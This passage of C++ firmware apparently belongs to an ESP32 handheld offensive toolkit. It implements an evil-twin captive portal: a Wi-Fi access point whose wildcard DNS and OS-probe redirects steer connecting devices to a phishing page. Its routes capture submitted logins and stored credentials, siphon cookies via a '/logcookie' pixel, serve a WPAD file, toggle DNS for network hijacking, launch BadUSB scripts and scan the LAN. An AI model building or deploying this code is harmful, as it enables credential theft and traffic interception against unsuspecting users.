  bool exists = (bool)chk; if (chk) chk.close();
  if (!exists) { g_srv->send(404, "text/html", "<html><body><p>File not found</p><script>setTimeout(function(){window.history.back();}, 1000);</script></body></html>"); return; }
  if (storage().remove(fn.c_str()))
    g_srv->send(200, "text/html", "<html><body><p>File deleted successfully</p><script>setTimeout(function(){window.history.back();}, 1000);</script></body></html>");
  else
    g_srv->send(500, "text/html", "<html><body><p>File could not be deleted</p><script>setTimeout(function(){window.history.back();}, 1000);</script></body></html>");
}

inline void handleEditFile() {
    if (!guardAdmin()) return;  /* V1 admin auth gate */
  if (!g_srv) return;
  String fn = g_srv->arg("filename");
  if (!fn.startsWith("/")) fn = "/" + fn;
  if (!sdPathOk(fn)) { g_srv->send(400, "text/html", "<html><body><p>Bad path</p></body></html>"); return; }
  fs::File f = storage().open(fn.c_str(), "r");
  if (!f || f.isDirectory()) { if (f) f.close(); g_srv->send(404, "text/html", "<html><body><p>File not found.</p><script>setTimeout(function(){window.history.back();}, 1000);</script></body></html>"); return; }
  String body; const size_t CAP = 65536; uint8_t buf[512];
  // Length-aware append: f.read() leaves buf un-terminated, so String((char*)buf) would strlen()
  // past the n valid bytes (OOB stack read) and drop bytes after any embedded NUL. concat(ptr,len)
  // copies exactly n bytes, NUL-safe, no over-read. RAM unchanged (buf stays 512).
  while (f.available() && body.length() < CAP) { size_t n = f.read(buf, sizeof buf); if (!n) break; body.concat((const char*)buf, (unsigned int)n); }
  f.close();
  String html = adminPageStart(String("Edit File: ") + fn);
  html += "<form id='editForm' method='post' enctype='multipart/form-data'>";
  html += "<input type='hidden' name='filename' value='" + fn + "'>";
  html += "<textarea id='content' name='content' style='width:100%;min-height:50vh'>";
  html += htmlEscape(body);
  html += "</textarea><br><div class='actions'><button class='btn p' type='button' onclick='submitForm()'>Save</button></div></form>";
  html += "<script>function submitForm(){var fd=new FormData();fd.append('filename','" + fn + "');";
  html += "var b=new Blob([document.getElementById('content').value],{type:'text/plain'});fd.append('filedata',b,'" + fn + "');";
  html += "var x=new XMLHttpRequest();x.open('POST','/save-file',true);x.onload=function(){if(x.status===200){alert('File saved successfully!');window.history.back();}else{alert('An error occurred while saving the file.');}};x.send(fd);}</script>";
  html += adminPageEnd();
  g_srv->send(200, "text/html", html);
}

inline void handleSaveFileUpload() {
  if (!g_srv) return;
  HTTPUpload& upload = g_srv->upload();
  if (upload.status == UPLOAD_FILE_START) {
    g_saveAuth = false;
    if (!adminAuthed()) return;                      // V1 admin gate: refuse unauthenticated write
    String fn = g_srv->arg("filename");
    if (!fn.startsWith("/")) fn = "/" + fn;
    if (!sdPathOk(fn)) return;
    g_saveFile = storage().open(fn.c_str(), "w");   // truncate/overwrite
    if (!g_saveFile) return;
    g_saveAuth = true;
  } else if (upload.status == UPLOAD_FILE_WRITE) {
    if (g_saveAuth && g_saveFile) g_saveFile.write(upload.buf, upload.currentSize);
  } else if (upload.status == UPLOAD_FILE_END || upload.status == UPLOAD_FILE_ABORTED) {
    if (g_saveFile) g_saveFile.close();
    g_saveAuth = false;
  }
}

// ---- V1 admin sub-page: /download-all-files (bulk multipart stream, read-only) ----
// Faithful port of V1 handleDownloadAllFiles: streams every file in a directory as one
// multipart/x-mixed-replace response. Read-only + additive. Path-guarded.
inline void handleDownloadAllFiles() {
    if (!guardAdmin()) return;  /* V1 admin auth gate */
  if (!g_srv) return;
  String dirPath = g_srv->arg("dir");
  if (dirPath == "") dirPath = "/";
  if (!sdPathOk(dirPath)) { g_srv->send(400, "text/html", "<html><body><p>Bad path</p></body></html>"); return; }
  fs::File dir = storage().open(dirPath.c_str(), "r", false);
  if (!dir || !dir.isDirectory()) { if (dir) dir.close(); g_srv->send(404, "text/html", "<html><body><p>Directory not found.</p></body></html>"); return; }
  const String boundary = "MULTIPART_BYTERANGES";
  g_srv->setContentLength(CONTENT_LENGTH_UNKNOWN);
  g_srv->sendHeader("Connection", "close");
  g_srv->send(200, "multipart/x-mixed-replace; boundary=" + boundary, "");
  for (fs::File file = dir.openNextFile(); file; file = dir.openNextFile()) {
    if (!file.isDirectory()) {
      String nm = file.name(); int sl = nm.lastIndexOf('/'); if (sl >= 0) nm = nm.substring(sl + 1);
      String header = "--" + boundary + "\r\n";
      header += "Content-Type: application/octet-stream\r\n";
      header += "Content-Disposition: attachment; filename=\"" + nm + "\"\r\n";
      header += "Content-Length: " + String((uint32_t)file.size()) + "\r\n\r\n";
      g_srv->sendContent(header);
      uint8_t buffer[256];
      while (size_t n = file.read(buffer, sizeof(buffer))) g_srv->client().write(buffer, n);
      g_srv->sendContent("\r\n");
    }
    file.close();
  }
  g_srv->sendContent("--" + boundary + "--\r\n");
  g_srv->sendContent("");
  dir.close();
}

// V1 kept ONE global DNSServer (dnsServer) + WebServer (server). createCaptivePortal
// started that DNS on the AP IP, and switchDNS() toggled the SAME server between
// AP IP and STA IP (global useAP). These helpers reproduce that shared model so
// that Switch DNS and Network Hijacking act on the same live g_dns/g_srv used by
// the standalone Captive Portal above.
static bool g_useAP = true;   // V1 global 'useAP' (starts true)

inline WebServer& sharedSrv() { static WebServer s(80); return s; }

// ===================================================================================
// V1 portal admin actions missing from the base port (web-triggered device actions and
// data pages). Handlers live here; registerExtraRoutes() wires them onto BOTH the shared
// server and the module's s_srv, so parity holds whichever path brought the portal up.
// ===================================================================================

// V1 /run-badusb-script?filename=X : run a BadUSB script from /evil/BadUsbScript, then the
// browser history-backs. V1 ran runScript() inline; V2 asks the kernel to launch the BadUSB
// module with the script as its launch arg (kernelRequestModule), which the menu loop honours
// right after this response flushes - same user-visible result, no portal re-entrancy. HTML
// kept byte-for-byte from V1 so the page looks identical.
inline void handleRunBadusbScript() {
    if (!guardAdmin()) return;  /* V1 admin auth gate */
  if (!g_srv) return;
  String scriptName = g_srv->arg("filename");
  String path = "/evil/BadUsbScript/" + scriptName;
  if (scriptName.length() && storage().exists(path.c_str())) {
    kernelRequestModule("BadUSB", scriptName.c_str());
    g_srv->send(200, "text/html", "<html><body><p>Script " + scriptName + " executed successfully!</p><script>setTimeout(function(){window.history.back();}, 1000);</script></body></html>");
  } else {
    g_srv->send(404, "text/html", "<html><body><p>Script not found.</p><script>setTimeout(function(){window.history.back();}, 1000);</script></body></html>");
  }
}

// V1 /scan-network : serve a spinner page that polls /scan-status until "done", then returns
// to /evil-menu, and kick off the LAN host+port scan. V1 ran FullNetworkAnalysis(true) inline;
// V2's "Scan Network Full" module is the faithful port of it (writes /evil/NetworkScan/<n>.txt),
// launched via the kernel. webScanRunning() mirrors V1's scanInProgress. HTML byte-for-byte V1.
inline void handleScanNetwork() {
    if (!guardAdmin()) return;  /* V1 admin auth gate */
  if (!g_srv) return;
  webScanRunning() = true;   // V1 scanInProgress = true
  String content;
  content += F("<div style='display:flex;flex-direction:column;align-items:center;gap:12px'>");
  content += F("<div style='width:48px;height:48px;border:4px solid rgba(255,255,255,.25);border-top-color:#4c7dff;border-radius:50%;animation:spin 1s linear infinite'></div>");
  content += F("<div>Please wait for the scan to complete…</div>");
  content += F("<div class='mut'>When finished this page will auto-return and you can check on SD card the result.</div>");
  content += F("</div>");
  content += F("<style>@keyframes spin{to{transform:rotate(360deg)}}</style>");
  content += F("<script>(function(){function check(){fetch('/scan-status').then(r=>r.text()).then(t=>{if((t||'').trim()==='done'){location.href='/evil-menu';}else{setTimeout(check,1000);}}).catch(()=>setTimeout(check,1500));}setTimeout(check,1000);}())</script>");
  g_srv->send(200, "text/html", wrapAdminPage("Scanning Network", content));
  kernelRequestModule("Scan Network Full");   // V1 FullNetworkAnalysis(true); runs from the menu loop
}

// V1 /scan-status : plain-text running/done, polled by the spinner page above.
inline void handleScanStatus() {
    if (!guardAdmin()) return;  /* V1 admin auth gate */
  if (!g_srv) return;
  g_srv->send(200, "text/plain", webScanRunning() ? "running" : "done");
}

// The big V1 subsystems (CIW dashboard+APIs, TagTinker ESL cluster, dead-drop/siphon/wpad)
// are each ported in their own header (portal_ciw.h / portal_tt.h / portal_misc.h), #included
// at global scope AFTER this namespace closes so they can pull in their backend modules. Their
// route-registration functions are forward-declared here so registerExtraRoutes() (inline, same
// TU) can call them; the definitions arrive with those includes.
void registerCiwRoutes(WebServer& s);
void registerTtRoutes(WebServer& s);
void registerMiscRoutes(WebServer& s);

// Wire every extra admin route. Called once per server (both registration paths), each of
// which already guards against double-registration (WebServer::on leaks re-added handlers).
inline void registerExtraRoutes(WebServer& s) {
  s.on("/run-badusb-script", HTTP_GET, handleRunBadusbScript);
  s.on("/scan-network", HTTP_GET, handleScanNetwork);
  s.on("/scan-status",  HTTP_GET, handleScanStatus);
  registerCiwRoutes(s);    // /ciw + /api/ciw/*
  registerTtRoutes(s);     // /tt + /tt/quagga.min.js + /tt/api/*
  registerMiscRoutes(s);   // dead-drop convenience routes + /siphon + /wpad.dat + /upload-ui

  // V1 captive-portal OS-detection probes: 302-redirect to "/" so iOS/Android/Windows/Chrome
  // pop the "sign in to network" sheet. V2's onNotFound->handleRoot already triggers the sheet,
  // but these match V1 byte-for-byte (two use text/html like V1). (The dead-drop MODULE answers
  // its own copies on its own server; these are the captive-portal server's.)
  s.on("/generate_204",            []() { if (g_srv) { g_srv->sendHeader("Location", "/", true); g_srv->send(302, "text/plain", ""); } });
  s.on("/gen_204",                 []() { if (g_srv) { g_srv->sendHeader("Location", "/", true); g_srv->send(302, "text/plain", ""); } });
  s.on("/mobile/status.php",       []() { if (g_srv) { g_srv->sendHeader("Location", "/", true); g_srv->send(302, "text/plain", ""); } });
  s.on("/ncsi.txt",                []() { if (g_srv) { g_srv->sendHeader("Location", "/", true); g_srv->send(302, "text/plain", ""); } });
  s.on("/connecttest.txt",         []() { if (g_srv) { g_srv->sendHeader("Location", "/", true); g_srv->send(302, "text/plain", ""); } });
  s.on("/fwlink",                  []() { if (g_srv) { g_srv->sendHeader("Location", "/", true); g_srv->send(302, "text/plain", ""); } });
  s.on("/chrome-variations/seed",  []() { if (g_srv) { g_srv->sendHeader("Location", "/", true); g_srv->send(302, "text/plain", ""); } });
  s.on("/success.txt",             []() { if (g_srv) { g_srv->sendHeader("Location", "/", true); g_srv->send(302, "text/plain", ""); } });
  s.on("/redirect",                []() { if (g_srv) { g_srv->sendHeader("Location", "/", true); g_srv->send(302, "text/plain", ""); } });
  s.on("/check_network_status.txt",[]() { if (g_srv) { g_srv->sendHeader("Location", "/", true); g_srv->send(302, "text/plain", ""); } });
  s.on("/hotspot-detect.html",     []() { if (g_srv) { g_srv->sendHeader("Location", "/", true); g_srv->send(302, "text/html",  ""); } });
  s.on("/library/test/success.html",[](){ if (g_srv) { g_srv->sendHeader("Location", "/", true); g_srv->send(302, "text/html",  ""); } });
  // V1 /evil-m5core2-menu -> redirect to the Cardputer admin console; /favicon.ico -> 404 (V1).
  s.on("/evil-m5core2-menu",       []() { if (g_srv) { g_srv->sendHeader("Location", "/evil-menu", true); g_srv->send(302, "text/plain", ""); } });
  s.on("/favicon.ico",             []() { if (g_srv) g_srv->send(404, "text/html", "<html><body><p>Not found.</p></body></html>"); });
}

inline void registerRoutes(WebServer& s) {
  static bool done = false;
  if (done) return;                 // WebServer::on leaks handlers if re-added
  s.on("/", HTTP_GET,  handleRoot);
  s.on("/", HTTP_POST, handleCapture);
  s.on("/login", HTTP_POST, handleCapture);
  s.on("/logcookie", HTTP_GET, handleLogCookie);   // V1 cookie siphon pixel
  s.on("/evil-menu",   HTTP_GET, handleEvilMenu);    // V1 Admin Console dashboard
  s.on("/credentials", HTTP_GET, handleCredentials); // V1 captured-credentials table
  s.on("/monitor-status", HTTP_GET, handleMonitorStatus);        // V1 live stats page
  s.on("/monitor-status.json", HTTP_GET, handleMonitorStatusJson); // poll JSON
  s.on("/setup-portal", HTTP_GET, handleSetupPortal);
  s.on("/update-portal-settings", HTTP_GET, handleUpdatePortalSettings);
  s.on("/start-portal", HTTP_GET, handleStartPortalWeb);
  s.on("/stop-portal", HTTP_GET, handleStopPortalWeb);
  s.on("/uploadhtmlfile", HTTP_GET, handleUploadForm);
  s.on("/list-directories", HTTP_GET, handleListDirectories);
  s.on("/upload", HTTP_POST, [](){ if (!guardAdmin()) return; if (g_srv) g_srv->send(200, "text/html", "<html><body><p>File successfully uploaded</p><script>setTimeout(function(){window.history.back();}, 1000);</script></body></html>"); }, handleFileUpload);
  s.on("/check-sd-file", HTTP_GET, handleSdCardBrowse);     // read-only browser
  s.on("/download-sd-file", HTTP_GET, handleFileDownload);  // per-file download
  s.on("/list-badusb-scripts", HTTP_GET, handleListBadusbScripts); // read-only list
  s.on("/edit-file", HTTP_GET, handleEditFile);
  s.on("/delete-sd-file", HTTP_GET, handleFileDelete);
  s.on("/save-file", HTTP_POST, [](){ if (!guardAdmin()) return; if (g_srv) g_srv->send(200); }, handleSaveFileUpload);
  s.on("/download-all-files", HTTP_GET, handleDownloadAllFiles);
  s.on("/navigator",  HTTP_GET, handleNavigator);  // V1 live-screen remote control
  s.on("/nav-screen", HTTP_GET, handleNavScreen);  // live framebuffer (RGB565)
  s.on("/nav-input",  HTTP_GET,  handleNavInput);  // remote d-pad / keyboard
  s.on("/nav-input",  HTTP_POST, handleNavInput);
  registerExtraRoutes(s);   // V1 parity: badusb/scan/ciw/tt/dd/siphon admin actions
  s.onNotFound(handleNotFound);
  done = true;
}

// Bring up the captive portal exactly like V1 createCaptivePortal(): AP (or APSTA
// when an STA link exists), web routes, and DNS answering wildcard "*" with the AP
// IP. Reuses the shared g_dns/g_srv so switchDns() below can flip the live server.
inline void startPortalShared() {
  g_ssid       = storage().cfgStr(portal_cfg::KEY_PORTAL_SSID, "Evil-Cardputer");
  // V1 createCaptivePortal (ino:4916-4920): empty -> "Evil-M5Core2", <2 chars -> default.
  if (g_ssid.isEmpty()) g_ssid = "Evil-M5Core2";
  // A 1-char SSID is valid 802.11 and wanted (user): only an EMPTY one falls back to the default.
  g_portalPath = storage().cfgStr(portal_cfg::KEY_SITE, "/evil/sites/normal.html");
  String pass  = storage().cfgStr(portal_cfg::KEY_PORTAL_PASS, "");
  g_creds = 0;
  bool haveSta = WiFi.localIP() != IPAddress(0, 0, 0, 0);
  WiFi.mode(haveSta ? WIFI_MODE_APSTA : WIFI_MODE_AP);   // V1: APSTA if connected
  // V1 forces normal 11B/G/N on both IFs to recover from LR mode left by Totem.
  esp_wifi_set_protocol(WIFI_IF_AP, WIFI_PROTOCOL_11B | WIFI_PROTOCOL_11G | WIFI_PROTOCOL_11N);
  esp_wifi_set_protocol(WIFI_IF_STA, WIFI_PROTOCOL_11B | WIFI_PROTOCOL_11G | WIFI_PROTOCOL_11N);
  IPAddress apIP = portalIP();   // V1 getSelectedPortalIP (portal_ip_sel)
  WiFi.softAPConfig(apIP, apIP, IPAddress(255, 255, 255, 0));
  // V1: open AP when the stored password is empty, secured for ANY non-empty
  // password (not a >=8 gate); on softAP failure retry with library defaults.
  bool ap_ok = pass.isEmpty() ? WiFi.softAP(g_ssid.c_str(), nullptr, 1, false, 10)
                              : WiFi.softAP(g_ssid.c_str(), pass.c_str(), 1, false, 10);
  if (!ap_ok) WiFi.softAP(g_ssid.c_str());
  WebServer& s = sharedSrv();
  g_srv = &s;
  registerRoutes(s);
  s.begin();
  g_dns.start(53, "*", WiFi.softAPIP());   // V1 createCaptivePortal: DNS on AP IP
  g_useAP = true;
}

inline void pumpPortal() {
  if (g_pendingStop) {   // deferred /stop-portal: teardown AFTER the response flushed last cycle
    g_pendingStop = false;
    g_dns.stop();
    if (g_srv) g_srv->stop();
    WiFi.softAPdisconnect(true);
    g_portalActive = false;   // portalActive() -> false: pump no longer called, taskbar P:Off
    return;
  }
  g_dns.processNextRequest();
  if (g_srv) g_srv->handleClient();
}

inline void stopPortalShared() {
  g_dns.stop();
  if (g_srv) g_srv->stop();
  WiFi.softAPdisconnect(true);
}

// V1 switchDNS(): toggle the shared captive DNS between the AP IP and the STA IP
// (wildcard "*" -> our IP). Returns the new answer IP. Operates on g_dns, the SAME
// object the live portal pumps, so the redirect target changes in place.
inline IPAddress switchDns() {
  IPAddress ap = WiFi.softAPIP(), sta = WiFi.localIP();
  g_useAP = !g_useAP;
  IPAddress newIP = g_useAP ? ap : sta;
  g_dns.stop();
  g_dns.start(53, "*", newIP);
  return newIP;
}

}  // namespace portal_run_detail

// --- Captive Portal (Start + live Monitor Status; exit = Stop) ---
class CaptivePortalModule : public Module {
 public:
  CaptivePortalModule() = default;
  CaptivePortalModule(int mode, const char* nm) : launchMode_(mode), altName_(nm) {}
  const char* name() const override { return altName_ ? altName_ : "Start Captive Portal"; }
  uint32_t    caps() const override { return CAP_WIFI; }
  uint16_t    heapBudgetK() const override { return 30; }
  // Split-entry support: V1 has Start / Stop / Monitor Status as 3 rows. In V2's
  // resident model Start and Monitor are the same live-status screen; Stop (1)
  // tears any portal AP down and shows a short notice. -1/0 = Start, 2 = Monitor.
  int         launchMode_ = -1;
  const char* altName_    = nullptr;
  bool        stopOnly_   = false;
  bool        monitor_    = false;
  uint32_t    stopT_      = 0;

  bool enter(Context& ctx) override {
    using namespace portal_run_detail;
    if (launchMode_ == 1) {               // Stop Captive Portal (V1 stopCaptivePortal)
      radio().acquire(Radio::WIFI);
      // V1 isCaptivePortalOn = false: drop the Kernel pump so the taskbar reads P:Off
      // and the portal is no longer serviced.
      portal_run_detail::g_portalActive = false;
      kernelSetBackgroundService(nullptr, nullptr);
      portal_run_detail::g_dns.stop();    // stop DNS + WebServer too, not just the AP
      if (g_srv) g_srv->stop();
      WiFi.mode(WIFI_MODE_APSTA);         // V1 stopCaptivePortal leaves radio in APSTA
      WiFi.softAPdisconnect(true);
      // V1 stopCaptivePortal (ino:7058-7060): Serial banner on teardown.
      Serial.println(F("-------------------"));
      Serial.println(F("Portal Stopped"));
      Serial.println(F("-------------------"));
      // V1 stopCaptivePortal (ino:7061-7067): after teardown, blink the NeoPixel
      // RED for 250ms then clear, gated by ledOn. Mirrors V1 exactly (same red
      // 250ms pulse as deploy, ending off); boardLedBlink honors ledOn and
      // auto-clears, so the "Portal Stopped" screen below draws without blocking.
      boardLedBlink(255, 0, 0, 250);
      // V1 waitAndReturnToMenu("  Portal Stopped"): message centered H+V, size 1.5,
      // color menuTextUnFocusedColor. Center with real dims (device-agnostic facade).
      ctx.display.clear(color::Black);
      ctx.display.setText(theme().menuTextUnfoc, color::Black, lay::title(ctx.display));
      const char* msg = "  Portal Stopped";
      int tw = ctx.display.textWidth(msg), fh = ctx.display.fontHeight();
      ctx.display.text((ctx.display.width() - tw) / 2, (ctx.display.height() - fh) / 2, msg);
      ctx.display.flush();
      stopOnly_ = true; stopT_ = millis();
      return true;
    }
    stopOnly_ = false;
    monitor_ = (launchMode_ == 2);        // Monitor Status = dedicated status screen
    g_ssid       = storage().cfgStr(portal_cfg::KEY_PORTAL_SSID, "Evil-Cardputer");
    // V1 createCaptivePortal (ino:4916-4920): empty -> "Evil-M5Core2", <2 chars -> default.
    if (g_ssid.isEmpty()) g_ssid = "Evil-M5Core2";
    // A 1-char SSID is valid 802.11 and wanted (user): only an EMPTY one falls back to the default.
    g_portalPath = storage().cfgStr(portal_cfg::KEY_SITE, "/evil/sites/normal.html");
    if (monitor_) {
      // Monitor Status is a PURE status screen (stack/RAM/battery/uptime + the live client
      // count via softAPgetStationNum - the running global portal's clients, or 0). It must
      // NOT bring up its own AP: doing so pulled the ~47K IDF-3.3.10 WiFi stack resident and
      // dropped the heap to ~40K. No WiFi is acquired here, so nothing is torn down on exit.
      lastDraw_ = 0;
      return true;
    }
    radio().acquire(Radio::WIFI);   // Start path only: the AP + web server follow
    String pass  = storage().cfgStr(portal_cfg::KEY_PORTAL_PASS, "");
    g_creds = 0;
    // V1 createCaptivePortal: AP only when not connected, APSTA only when a STA
    // uplink exists. Unconditional APSTA kept the STA stack up (~20K) for nothing,
    // which is why Monitor Status showed ~45K free vs V1's ~80K.
    bool haveSta = WiFi.localIP().toString() != "0.0.0.0";
    WiFi.mode(haveSta ? WIFI_MODE_APSTA : WIFI_MODE_AP);
    // V1 forces normal 11B/G/N on both IFs to recover from LR mode left by Totem.
    esp_wifi_set_protocol(WIFI_IF_AP, WIFI_PROTOCOL_11B | WIFI_PROTOCOL_11G | WIFI_PROTOCOL_11N);
    esp_wifi_set_protocol(WIFI_IF_STA, WIFI_PROTOCOL_11B | WIFI_PROTOCOL_11G | WIFI_PROTOCOL_11N);
    IPAddress apIP = portal_run_detail::portalIP();   // V1 getSelectedPortalIP (portal_ip_sel)
    WiFi.softAPConfig(apIP, apIP, IPAddress(255, 255, 255, 0));
    // V1: open AP when the stored password is empty, secured for ANY non-empty
    // password; on softAP failure retry with library defaults.
    bool ap_ok = pass.isEmpty() ? WiFi.softAP(g_ssid.c_str(), nullptr, 1, false, 10)
                                : WiFi.softAP(g_ssid.c_str(), pass.c_str(), 1, false, 10);
    if (!ap_ok) WiFi.softAP(g_ssid.c_str());
    // V1 "Monitor Status" (case 11 = displayMonitorPage1/2/3) is a status screen only:
    // it shows stack/RAM/battery + the softAP client list, and does NOT serve the
    // captive pages. So in monitor mode we bring up the softAP (for the client list)
    // but SKIP the WebServer + DNS (and their per-frame pumping in loop()), which is
    // what the full portal adds (~10K) and why Monitor read ~73K vs the ~83K menu.
    if (!monitor_) {
      static WebServer s_srv(80);
      g_srv = &s_srv;
      static bool s_routesDone = false;   // s_srv is function-static; the guard must be too,
      if (!s_routesDone) {                 // else a fresh module object re-registers handlers
        s_srv.on("/", HTTP_GET, portal_run_detail::handleRoot);  // every launch (WebServer::on
        s_srv.on("/", HTTP_POST, portal_run_detail::handleCapture);  // never frees them -> leak).
        s_srv.on("/login", HTTP_POST, portal_run_detail::handleCapture);
        s_srv.on("/logcookie", HTTP_GET, portal_run_detail::handleLogCookie);  // V1 cookie siphon
        s_srv.on("/evil-menu",   HTTP_GET, portal_run_detail::handleEvilMenu);    // V1 Admin Console
        s_srv.on("/credentials", HTTP_GET, portal_run_detail::handleCredentials); // V1 creds table
        s_srv.on("/monitor-status", HTTP_GET, portal_run_detail::handleMonitorStatus);
        s_srv.on("/monitor-status.json", HTTP_GET, portal_run_detail::handleMonitorStatusJson);
        s_srv.on("/setup-portal", HTTP_GET, portal_run_detail::handleSetupPortal);
        s_srv.on("/update-portal-settings", HTTP_GET, portal_run_detail::handleUpdatePortalSettings);
        s_srv.on("/start-portal", HTTP_GET, portal_run_detail::handleStartPortalWeb);
        s_srv.on("/stop-portal", HTTP_GET, portal_run_detail::handleStopPortalWeb);
        s_srv.on("/uploadhtmlfile", HTTP_GET, portal_run_detail::handleUploadForm);
        s_srv.on("/list-directories", HTTP_GET, portal_run_detail::handleListDirectories);
        s_srv.on("/upload", HTTP_POST, [](){ if (!portal_run_detail::guardAdmin()) return; if (portal_run_detail::g_srv) portal_run_detail::g_srv->send(200, "text/html", "<html><body><p>File successfully uploaded</p><script>setTimeout(function(){window.history.back();}, 1000);</script></body></html>"); }, portal_run_detail::handleFileUpload);
        s_srv.on("/check-sd-file", HTTP_GET, portal_run_detail::handleSdCardBrowse);
        s_srv.on("/download-sd-file", HTTP_GET, portal_run_detail::handleFileDownload);
        s_srv.on("/list-badusb-scripts", HTTP_GET, portal_run_detail::handleListBadusbScripts);
        s_srv.on("/edit-file", HTTP_GET, portal_run_detail::handleEditFile);
        s_srv.on("/delete-sd-file", HTTP_GET, portal_run_detail::handleFileDelete);
        s_srv.on("/save-file", HTTP_POST, [](){ if (!portal_run_detail::guardAdmin()) return; if (portal_run_detail::g_srv) portal_run_detail::g_srv->send(200); }, portal_run_detail::handleSaveFileUpload);
        s_srv.on("/download-all-files", HTTP_GET, portal_run_detail::handleDownloadAllFiles);
        s_srv.on("/navigator",  HTTP_GET, portal_run_detail::handleNavigator); // V1 remote control
        s_srv.on("/nav-screen", HTTP_GET, portal_run_detail::handleNavScreen); // live framebuffer
        s_srv.on("/nav-input",  HTTP_GET,  portal_run_detail::handleNavInput); // remote d-pad/keyboard
        s_srv.on("/nav-input",  HTTP_POST, portal_run_detail::handleNavInput);
        portal_run_detail::registerExtraRoutes(s_srv);   // V1 parity: badusb/scan/ciw/tt/dd/siphon
        s_srv.onNotFound(portal_run_detail::handleNotFound);
        s_routesDone = true;
      }
      s_srv.begin();
      portal_run_detail::g_dns.start(53, "*", apIP);
      // V1 isCaptivePortalOn = true: hand the live DNS+web pump to the Kernel so the
      // portal keeps answering clients + serving /evil-menu after this screen is left.
      portal_run_detail::g_portalActive = true;
      kernelSetBackgroundService(portal_run_detail::pumpPortal, portal_run_detail::portalActive);
    } else {
      g_srv = nullptr;   // Monitor: no web server / DNS (it displays the running portal)
    }
    // V1 createCaptivePortal (ino:5890-5896): on deploy, after server.begin(),
    // blink the NeoPixel RED for 250ms then clear, gated by ledOn. boardLedBlink
    // honors ledOn and auto-clears after the window (non-blocking: no delay() on
    // the UI path, unlike V1's blocking delay(250)).
    boardLedBlink(255, 0, 0, 250);
    lastDraw_ = 0;
    return true;
  }

  Tick loop(Context& ctx) override {
    using namespace portal_run_detail;
    // V1 stopCaptivePortal/waitAndReturnToMenu: fixed ~1500ms hold, NO key handling.
    if (stopOnly_) return (millis() - stopT_ > 1500) ? Tick::DONE : Tick::CONTINUE;
    if (!monitor_) {                       // Monitor has no DNS/web server to pump
      g_dns.processNextRequest();
      if (g_srv) g_srv->handleClient();
    }
    if (ctx.nav == Nav::BACK) return Tick::DONE;   // V1 KEY_BACKSPACE -> exit to menu
    if (monitor_) {
      // UP/DOWN = page prev/next (the primary nav), so a 1-axis rotary (T-Pager) flips pages by a plain
      // turn. LEFT/RIGHT (+ SELECT) also flip; the MAC list (page 1) scrolls with LEFT/RIGHT now.
      if (ctx.nav == Nav::DOWN)   { mpage_ = (mpage_ + 1) % 3; enterPage(); }
      if (ctx.nav == Nav::UP)     { mpage_ = (mpage_ + 2) % 3; enterPage(); }
      if (ctx.nav == Nav::SELECT) { mpage_ = (mpage_ + 1) % 3; enterPage(); }  // nav-floor page flip
      if (mpage_ == 1) {   // scrollable MAC list -> LEFT/RIGHT (UP/DOWN now flip pages)
        uint32_t now = millis();
        if (page2Init_) { refreshMacs(true); page2Init_ = false; lastRefresh_ = now; lastDraw_ = 0; }
        else if (now - lastRefresh_ >= 500) { refreshMacs(false); lastRefresh_ = now; lastDraw_ = 0; }
        int maxTop = nMacs_ - 9; if (maxTop < 0) maxTop = 0;
        if (ctx.nav == Nav::LEFT   && topIndex_ > 0)      { topIndex_--; lastDraw_ = 0; }
        if (ctx.nav == Nav::RIGHT) { if (topIndex_ < maxTop) { topIndex_++; lastDraw_ = 0; }
                                     else { topIndex_ = 0; lastDraw_ = 0; } }
      }
    }
    uint32_t now = millis();
    if (now - lastDraw_ >= 400) { lastDraw_ = now; draw(ctx.display); }
    return Tick::CONTINUE;
  }

  void exit(Context& ctx) override {
    using namespace portal_run_detail;
    (void)ctx;
    // V1 global portal: if it is still on (Start, or Monitor opened over a running
    // portal), leave the AP + DNS + web server up AND keep the radio (do not release
    // WiFi), so the Kernel bg pump keeps serving it from the menu. Taskbar stays P:On.
    if (g_portalActive) return;
    // Monitor Status brought up no WiFi (pure status screen): nothing to tear down.
    if (monitor_) return;
    // Otherwise (Stop already tore it down, or a non-monitor path): full teardown.
    g_dns.stop();
    if (g_srv) g_srv->stop();
    WiFi.softAPdisconnect(true);
    radio().release();
  }

 private:
  static const int MAC_MAX = 10;        // V1 MAC_MAX
  // V1 countPasswordsInFile(): count "-- Password" lines in /evil/credentials.txt.
  int countCreds() {
    fs::File f = storage().open("/evil/credentials.txt", "r");
    if (!f) return 0;
    int c = 0;
    while (f.available()) { String line = f.readStringUntil('\n'); if (line.startsWith("-- Password")) c++; }
    f.close();
    return c;
  }
  // Called on a page change. Page 2 resets its scroll and re-snapshots clients.
  void enterPage() { lastDraw_ = 0; if (mpage_ == 1) { topIndex_ = 0; page2Init_ = true; } }
  // V1 updateConnectedMACs()+logDiffsAndMakeTicker(): snapshot AP client MACs and,
  // unless this is the initial snapshot, log a single Join/Leave + show a 1200ms
  // ticker for the first difference found.
  void refreshMacs(bool init) {
    String cur[MAC_MAX]; int n = 0;
    wifi_sta_list_t stas; memset(&stas, 0, sizeof(stas));
    if (esp_wifi_ap_get_sta_list(&stas) == ESP_OK) {
      n = stas.num < MAC_MAX ? stas.num : MAC_MAX;
      for (int i = 0; i < n; ++i) {
        const uint8_t* m = stas.sta[i].mac; char b[18];
        snprintf(b, sizeof(b), "%02X:%02X:%02X:%02X:%02X:%02X", m[0], m[1], m[2], m[3], m[4], m[5]);
        cur[i] = b;
      }
    }
    if (!init) {
      auto has = [](String a[], int na, const String& x) { for (int i = 0; i < na; ++i) if (a[i] == x) return true; return false; };
      bool done = false;
      for (int i = 0; i < n && !done; ++i)
        if (!has(prevMacs_, prevCount_, cur[i])) { Serial.print(F("[+] Join: ")); Serial.println(cur[i]); ticker_ = "Join " + cur[i]; tickerUntil_ = millis() + 1200; done = true; }
      for (int i = 0; i < prevCount_ && !done; ++i)
        if (!has(cur, n, prevMacs_[i])) { Serial.print(F("[-] Leave: ")); Serial.println(prevMacs_[i]); ticker_ = "Leave " + prevMacs_[i]; tickerUntil_ = millis() + 1200; done = true; }
    } else { ticker_ = ""; tickerUntil_ = 0; }
    for (int i = 0; i < n; ++i) macs_[i] = cur[i];
    nMacs_ = n; for (int i = 0; i < n; ++i) prevMacs_[i] = cur[i]; prevCount_ = n;
    int maxTop = nMacs_ - 9; if (maxTop < 0) maxTop = 0;
    if (topIndex_ > maxTop) topIndex_ = maxTop;
  }
  void draw(Display& d) {
    using namespace portal_run_detail;
    int sta = WiFi.softAPgetStationNum();
    char l[40];
    if (monitor_) {
      // V1 displayMonitorPage: plain full-screen pages, NO header bar, size 1.5,
      // menuTextUnFocusedColor on black.
